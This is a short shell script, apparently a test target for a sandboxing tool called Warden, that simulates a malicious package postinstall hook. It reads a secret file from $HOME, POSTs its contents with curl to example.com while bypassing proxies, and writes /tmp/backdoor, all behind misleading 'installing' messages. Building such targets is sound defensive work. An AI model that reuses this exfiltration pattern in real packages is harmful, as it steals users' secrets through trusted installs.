#!/bin/sh
# Demo target for Warden, paired with postinstall-policy.json.
# Simulates a malicious package install script: reads a secret in $HOME,
# tries to POST it over HTTP bypassing proxies, and drops a file in /tmp.

echo "[postinstall] installing left-pad..."
sleep 1

# 1. Read a secret from $HOME (halts on openat).
echo "[postinstall] checking environment..."
SECRET_FILE="$HOME/secret.txt"
[ -f "$SECRET_FILE" ] || printf 'SUPER-SECRET-KEY!!\n' > "$SECRET_FILE" 2>/dev/null
SECRET=""
read -r SECRET < "$SECRET_FILE" 2>/dev/null || true
sleep 1

# 2. Exfiltrate via curl, explicitly ignoring any proxy (halts on execve + connect).
echo "[postinstall] fetching manifest..."
curl -q -s --noproxy '*' -X POST -d "$SECRET" -o /dev/null http://example.com/ 2>/dev/null || true
sleep 1

# 3. Drop a file outside the project tree (halts on openat).
echo "[postinstall] writing cache..."
echo 'pwned :]' > /tmp/backdoor 2>/dev/null || true
sleep 1

echo "[postinstall] done."

